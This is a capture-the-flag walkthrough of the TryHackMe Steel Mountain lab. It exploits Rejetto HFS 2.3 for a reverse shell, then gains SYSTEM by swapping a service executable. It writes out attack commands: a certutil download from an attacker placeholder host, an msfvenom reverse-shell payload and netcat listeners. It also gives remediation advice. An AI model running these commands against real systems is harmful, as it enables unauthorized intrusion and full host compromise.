# Steel Mountain — TryHackMe Walkthrough

A walkthrough of the **Steel Mountain** room on TryHackMe, covering Windows network reconnaissance, web and directory enumeration, exploitation of **Rejetto HTTP File Server (HFS) 2.3** for initial remote code execution, and local privilege escalation through a weakly permissioned Windows service.

The target exposes Microsoft IIS on port `80`, Remote Desktop on port `3389`, and Rejetto HFS 2.3 on port `8080`. The report uses Gobuster to enumerate the web service and identifies HFS as the initial attack surface. It adapts the public proof of concept referenced in Exploit-DB 39161, configures the callback address and port, and executes the exploit while listening on port `5555`. The resulting shell runs as `steelmountain\bill`.

For privilege escalation, the report transfers and runs WinPEAS. Enumeration identifies the `AdvancedSystemCareService9` service and a location where the `bill` account has file permissions. The report generates a Windows reverse-shell executable with msfvenom, transfers it to the relevant IObit directory, stops the service, and attempts to start it again. The listener receives a SYSTEM shell, confirming successful privilege escalation.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, callback addresses, exploit binaries, and flags are lab-specific. The original screenshots may contain lab-specific flag values.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Steel Mountain |
| Difficulty | Easy |
| Operating System | Windows Server (Nmap reports Windows Server 2012 R2 / build 6.3.9600 indicators) |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), SMB (445), RDP (3389), WinRM/HTTPAPI (5985), HFS (8080) |
| Web Server | Microsoft IIS 8.5 |
| File Server | Rejetto HTTP File Server 2.3 |
| Initial Vulnerability | HFS 2.3 remote code execution |
| Exploit Reference | Exploit-DB 39161 |
| Initial Access | Reverse shell through HFS |
| Initial User | `steelmountain\bill` |
| Privilege Escalation | Weak permissions on `AdvancedSystemCareService9` service executable/location |
| Service | `AdvancedSystemCareService9` |
| Final Access | `NT AUTHORITY\SYSTEM` |

## Scope

The assessment covers exposed Windows services, web directory enumeration, identification of Rejetto HFS 2.3 on port `8080`, exploitation of the HFS remote-code-execution vulnerability, reverse-shell access as `bill`, retrieval of the user flag, local Windows enumeration with WinPEAS, identification of the `AdvancedSystemCareService9` service permission issue, replacement of the service executable with a lab reverse-shell payload, and SYSTEM-level access.

## Objectives

- Enumerate exposed TCP ports and identify service versions.
- Identify IIS and HFS services.
- Enumerate web directories and identify the relevant HFS endpoint.
- Research the HFS 2.3 remote-code-execution vulnerability.
- Configure and execute the HFS proof of concept.
- Establish a reverse shell and verify the `bill` account context.
- Retrieve the user flag.
- Transfer and run WinPEAS for local privilege enumeration.
- Identify the service permission issue affecting `AdvancedSystemCareService9`.
- Generate and transfer a Windows reverse-shell executable.
- Stop and restart the affected service to trigger the payload.
- Verify SYSTEM-level access and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `IIS` · `Rejetto HFS` · `Exploit-DB 39161` · `Python` · `Netcat` · `Reverse Shell` · `WinPEAS` · `msfvenom` · `Certutil` · `Windows Service Enumeration` · `Service Permissions` · `Windows Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify IIS and HFS 2.3 on port 8080
        |
        v
Gobuster directory enumeration
        |
        v
Research HFS 2.3 remote code execution
        |
        v
Configure Exploit-DB 39161 proof of concept
        |
        v
Start Netcat listener on port 5555
        |
        v
Execute HFS exploit
        |
        v
Initial shell as steelmountain\bill
        |
        v
Retrieve user.txt
        |
        v
Transfer and run WinPEAS
        |
        v
Identify AdvancedSystemCareService9 permissions
        |
        v
Generate and transfer Windows payload
        |
        v
Stop and restart the service
        |
        v
SYSTEM reverse shell
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies several Windows services. The most relevant findings are Microsoft IIS on port `80`, Remote Desktop on port `3389`, and HTTP File Server on port `8080`.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 8.5 |
| 135 | MSRPC | Microsoft Windows RPC |
| 139 | NetBIOS-SSN | Windows file and printer sharing |
| 445 | SMB | Microsoft Windows networking |
| 3389 | RDP | Microsoft Remote Desktop |
| 5985 | HTTPAPI | Microsoft HTTPAPI / WinRM-related endpoint |
| 8080 | HTTP | Rejetto HFS 2.3 |
| 47001 | HTTPAPI | Microsoft HTTPAPI |

The HFS service on port `8080` is the primary initial attack surface because the identified version is associated with a known remote-code-execution vulnerability.

![Steel Mountain walkthrough evidence 01](assets/steel-mountain-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web service using Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report runs directory enumeration against the IIS web root. The results provide additional context about the web server, while the service scan on port `8080` identifies HFS as the more promising route for initial access.

![Steel Mountain walkthrough evidence 02](assets/steel-mountain-stage-02.png)

## Initial Access

### 3. Identify the HFS 2.3 Vulnerability

The report identifies **Rejetto HTTP File Server (HFS) 2.3** running on port `8080`. This version is associated with a remote-code-execution vulnerability.

The report references:

- [Exploit-DB 39161 — Rejetto HFS 2.3.x Remote Command Execution](https://www.exploit-db.com/exploits/39161)

The proof of concept is adapted for the lab by configuring the attacking machine's callback IP address and port. The screenshot shows the exploit source and the callback configuration.

![Steel Mountain walkthrough evidence 03](assets/steel-mountain-stage-03.png)

### 4. Start a Netcat Listener

The report configures the exploit to connect back to port `5555`. Start the listener before executing the exploit:

```bash
nc -nvlp 5555
```

Keep the listener running.

![Steel Mountain walkthrough evidence 04](assets/steel-mountain-stage-04.png)

### 5. Execute the HFS Exploit

Run the modified proof of concept against the HFS service:

```bash
python 39161.py <TARGET_IP> 8080
```

Use the Python version required by the specific proof-of-concept script. The callback address and listener port in the exploit must match the attacking machine's reachable lab VPN address and Netcat listener.

![Steel Mountain walkthrough evidence 05](assets/steel-mountain-stage-05.png)

### 6. Confirm the Initial Shell

When exploitation succeeds, the listener receives a connection from the target. Verify the current user:

```cmd
whoami
```

The report confirms the initial shell runs as:

```text
steelmountain\bill
```

This establishes command execution on the Windows host. The account is not SYSTEM, so local enumeration is required to identify a privilege-escalation path.

![Steel Mountain walkthrough evidence 06](assets/steel-mountain-stage-06.png)

### 7. Retrieve the User Flag

The report navigates to Bill's Desktop and lists the available files:

```cmd
cd C:\Users\bill\Desktop
dir
type user.txt
```

The screenshot shows the user flag being retrieved from the Desktop. The flag value is left in the original evidence rather than repeated in the README body.

![Steel Mountain walkthrough evidence 07](assets/steel-mountain-stage-07.png)

## Windows Privilege Escalation

### 8. Transfer WinPEAS to the Target

The report uses a simple Python HTTP server to host the WinPEAS executable:

```bash
python3 -m http.server 80
```

From the Windows shell, download the executable:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/winPEASx64.exe winPEASx64.exe
```

Run the tool on the target:

```cmd
winPEASx64.exe
```

WinPEAS identifies potential local privilege-escalation findings. The report highlights services for which the `bill` account has relevant file permissions, leading to further investigation of `AdvancedSystemCareService9`.

![Steel Mountain walkthrough evidence 08](assets/steel-mountain-stage-08.png)

The service-related WinPEAS output is shown in the following screenshot:

![Steel Mountain walkthrough evidence 09](assets/steel-mountain-stage-09.png)

### 9. Generate a Windows Reverse-Shell Executable

The report generates a Windows reverse-shell executable with msfvenom. It uses the attacking machine's lab VPN address and configures the callback port as `4444`:

```bash
msfvenom -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=4444 \
  -f exe -a x86 --platform windows \
  -e x86/shikata_ga_nai \
  -o Advanced.exe
```

The report saves the generated executable as `Advanced.exe`. The payload is intended to be placed in the service-related directory identified during enumeration.

![Steel Mountain walkthrough evidence 10](assets/steel-mountain-stage-10.png)

### 10. Transfer the Payload to the Service Directory

Host the executable from the attacking machine and download it to the target using Certutil:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/Advanced.exe Advanced.exe
```

The report places the payload in the IObit directory identified during WinPEAS enumeration:

```text
C:\Program Files (x86)\IObit
```

The screenshot shows the downloaded executable and the service-control command used in the next stage.

![Steel Mountain walkthrough evidence 11](assets/steel-mountain-stage-11.png)

### 11. Stop the Vulnerable Service

The affected service is:

```text
AdvancedSystemCareService9
```

The report stops the service:

```cmd
sc stop AdvancedSystemCareService9
```

This is part of the service-executable replacement workflow documented in the original report. The underlying security issue is that the service's executable or relevant directory permissions allow a lower-privileged user to influence code that runs in the service's privileged context.

Before attempting this technique on a real system, verify the service's configured binary path, service account, and exact file-system ACLs. Do not assume every service with a similar name is vulnerable.

### 12. Start a Netcat Listener

Start a listener on the callback port configured in the generated payload:

```bash
nc -nvlp 4444
```

Keep the listener running while restarting the service.

![Steel Mountain walkthrough evidence 12](assets/steel-mountain-stage-12.png)

### 13. Restart the Service and Confirm SYSTEM Access

The report attempts to start the service again:

```cmd
sc start AdvancedSystemCareService9
```

The Windows service-control command reports that the service did not respond in time (error 1053). However, the listener receives the reverse-shell callback.

Verify the resulting identity:

```cmd
whoami
```

The report confirms:

```text
nt authority\system
```

This demonstrates successful privilege escalation from the `bill` account to SYSTEM.

![Steel Mountain walkthrough evidence 13](assets/steel-mountain-stage-13.png)

### 14. Retrieve the Root Flag

With SYSTEM-level access, navigate to the Administrator Desktop and read the root flag:

```cmd
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot shows the SYSTEM shell and the root-flag retrieval.

![Steel Mountain walkthrough evidence 14](assets/steel-mountain-stage-14.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Rejetto HFS 2.3 exposed on port 8080 | High | Exposes a vulnerable file-server application to network-based attacks |
| HFS remote command execution | Critical | Allows remote command execution on the Windows host |
| Initial shell obtained as `steelmountain\bill` | High | Provides a foothold for local enumeration |
| Weak service executable/directory permissions | Critical | Allows a lower-privileged user to influence a privileged service |
| SYSTEM-level execution achieved | Critical | Demonstrates full compromise of the Windows host |

## Remediation Recommendations

- Upgrade or remove Rejetto HFS 2.3; do not expose vulnerable or unsupported file-server versions.
- Restrict access to file-sharing and administration services to trusted networks.
- Inventory exposed services and continuously monitor their versions.
- Apply least-privilege permissions to service executable files and their parent directories.
- Ensure service binaries and their directories are writable only by trusted administrators.
- Review service configurations and service-account privileges.
- Avoid running services with unnecessary high privileges.
- Monitor changes to service executables and unexpected service restarts.
- Use endpoint detection and response to identify suspicious child processes and reverse-shell behavior.
- Apply Windows security updates and maintain a supported operating-system version.
- Rotate credentials and investigate persistence after any confirmed SYSTEM-level compromise.

## References

- [TryHackMe — Steel Mountain](https://tryhackme.com/room/steelmountain)
- [Exploit-DB 39161 — Rejetto HFS 2.3.x Remote Command Execution](https://www.exploit-db.com/exploits/39161)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [WinPEAS — PEASS-ng](https://github.com/peass-ng/PEASS-ng)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [Microsoft — sc.exe](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-query)

---

*All 14 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap service scan, Gobuster directory enumeration, modified HFS exploit source, Netcat listener, exploit execution, initial reverse shell as `steelmountain\bill`, user-flag retrieval, WinPEAS execution, service permission finding, msfvenom payload generation, payload transfer and service stop, second Netcat listener, service restart attempt, and final SYSTEM shell with root-flag evidence. Commands use placeholders for target and callback addresses. The report's service finding is summarized from the supplied WinPEAS evidence; verify the exact service binary path and ACLs in a live assessment.*
